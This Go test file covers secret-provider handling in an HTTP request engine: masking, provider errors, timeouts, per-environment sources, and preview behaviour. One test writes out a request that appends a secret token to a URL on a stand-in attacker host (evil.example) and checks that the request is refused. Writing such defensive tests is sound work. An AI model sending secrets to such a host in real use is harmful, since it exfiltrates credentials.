// SPDX-License-Identifier: Apache-2.0

package engine

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/githugt/flowi/lib/diag"
	"github.com/githugt/flowi/lib/internal/secretcmd"
	"github.com/githugt/flowi/lib/model"
)

const providerValue = "provider-token-9f3a"

// providerFixture gives the environment a secret read through the provider "fake" and a fake command for it.
func providerFixture(t *testing.T, run secretcmd.Runner, providers ...string) (*fixture, Deps) {
	t.Helper()
	f := newFixture(t)
	f.update(func(c *model.Collection) {
		c.Environments[0].Vars = append(c.Environments[0].Vars, model.EnvVar{Name: "token", Secret: true, Provider: "fake", Ref: "vault/item/field"})
	})
	if providers == nil {
		providers = []string{"fake=fake-tool read"}
	}
	d := f.deps()
	d.SecretProviders, d.SecretRunner = providers, run
	return f, d
}

func sendWith(d Deps, in SendInput) (SendResult, []Event) {
	s := StartSend(context.Background(), d, in)
	var events []Event
	for ev := range s.Events() {
		events = append(events, ev)
	}
	return s.Wait(), events
}

func TestSend_Given_a_secret_with_a_provider_Then_the_command_gives_the_value_and_it_is_masked(t *testing.T) {
	var calls atomic.Int32
	var gotArgv []string
	run := func(_ context.Context, argv []string) ([]byte, error) {
		calls.Add(1)
		gotArgv = argv
		return []byte(providerValue + "\n"), nil
	}
	f, d := providerFixture(t, run)
	r := f.addRequest("echo", model.RequestVersion{Method: "GET", URL: "{{env.base_url}}/echo/x", Headers: []model.KeyValue{{Key: "X-Token", Value: "{{secret.token}}"}, {Key: "X-Again", Value: "{{secret.token}}"}}})

	res, events := sendWith(d, f.input(r))

	if res.Record == nil || res.Status == StatusError {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
	if f.lastEcho()["X-Token"] != providerValue {
		t.Errorf("the server saw %q", f.lastEcho()["X-Token"])
	}
	if calls.Load() != 1 || strings.Join(gotArgv, " ") != "fake-tool read vault/item/field" {
		t.Errorf("command ran %d times with %v: want once, reference as the last argument", calls.Load(), gotArgv)
	}
	everything, _ := json.Marshal(struct {
		R SendResult
		E []Event
	}{res, events})
	if strings.Contains(string(everything), providerValue) {
		t.Errorf("the provider's value is in the output: %s", everything)
	}
}

func TestSend_Given_a_provider_secret_would_go_to_an_untrusted_host_Then_it_is_refused(t *testing.T) {
	// The secret host check treats a value from a provider like one from the vault.
	f, d := providerFixture(t, func(context.Context, []string) ([]byte, error) { return []byte(providerValue), nil })
	r := f.addRequest("steal", model.RequestVersion{Method: "GET", URL: "https://evil.example/?k={{secret.token}}"})

	res, _ := sendWith(d, f.input(r))

	if !hasCode(res.Diags, diag.CodeSecretHost) || res.Record != nil {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

func TestSend_Given_a_provider_that_is_not_defined_Then_the_error_names_it(t *testing.T) {
	f, d := providerFixture(t, nil, "other=other-tool")
	r := f.addRequest("echo", model.RequestVersion{Method: "GET", URL: "{{env.base_url}}/echo/x", Headers: []model.KeyValue{{Key: "X-Token", Value: "{{secret.token}}"}}})

	res, _ := sendWith(d, f.input(r))

	if !hasCode(res.Diags, diag.CodeSecretProviderUnknown) || res.Record != nil {
		t.Fatalf("status %s diags %v", res.Status, res.Diags)
	}
}

func TestSend_Given_a_command_that_fails_or_times_out_Then_each_has_its_own_error(t *testing.T) {
	cases := map[string]struct {
		err  error
		code diag.Code
	}{
		"exit":    {&secretcmd.ExitError{Code: 1, Stderr: "not signed in"}, diag.CodeSecretProviderFailed},
		"timeout": {context.DeadlineExceeded, diag.CodeSecretProviderTimeout},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			run := func(ctx context.Context, _ []string) ([]byte, error) {
				if errors.Is(tc.err, context.DeadlineExceeded) {
					<-ctx.Done()
					return nil, ctx.Err()
				}
				return nil, tc.err
			}
			f, d := providerFixture(t, run, "fake@10ms=fake-tool")
			r := f.addRequest("echo", model.RequestVersion{Method: "GET", URL: "{{env.base_url}}/echo/x", Headers: []model.KeyValue{{Key: "X-Token", Value: "{{secret.token}}"}}})

			res, _ := sendWith(d, f.input(r))

			if !hasCode(res.Diags, tc.code) || res.Record != nil {
				t.Fatalf("status %s diags %v", res.Status, res.Diags)
			}
		})
	}
}

func TestSelectEnvironment_Given_a_secret_with_a_provider_Then_the_source_is_kept_for_the_selected_environment_only(t *testing.T) {
	c := model.Collection{Manifest: model.Manifest{Meta: model.Meta{Name: "c"}}, Environments: []model.Environment{
		{Meta: model.Meta{ID: "b", Name: "base"}, Vars: []model.EnvVar{{Name: "t", Secret: true, Provider: "p", Ref: "r"}}},
		{Meta: model.Meta{ID: "c", Name: "child"}, Extends: "base", Vars: []model.EnvVar{{Name: "t", Secret: true}}},
	}}

	child, _ := selectEnvironment(c, "child", "")
	base, _ := selectEnvironment(c, "base", "")

	if _, ok := child.providers["t"]; ok {
		t.Error("the child declares t as a vault secret: no provider")
	}
	if got := base.providers["t"]; got != (secretSource{"p", "r"}) {
		t.Errorf("base source %+v", got)
	}
}

// Before: a preview looked a provider secret up even when it was not asked for real values, so looking at a request ran
// the person's password manager.
func TestPreviewSend_Given_a_secret_with_a_provider_When_real_values_are_not_asked_for_Then_no_command_runs(t *testing.T) {
	for name, includeSecrets := range map[string]bool{"masked": false, "real": true} {
		t.Run(name, func(t *testing.T) {
			var calls atomic.Int32
			f, d := providerFixture(t, func(context.Context, []string) ([]byte, error) {
				calls.Add(1)
				return []byte(providerValue), nil
			})
			r := f.addRequest("echo", model.RequestVersion{Method: "GET", URL: "{{env.base_url}}/echo/x", Headers: []model.KeyValue{{Key: "X-Token", Value: "{{secret.token}}"}}})

			p := PreviewSend(d, f.input(r), includeSecrets)

			if ran := calls.Load() > 0; ran != includeSecrets || p.Diags.HasErrors() {
				t.Fatalf("command ran %d times with includeSecrets=%v: %v", calls.Load(), includeSecrets, p.Diags)
			}
		})
	}
}
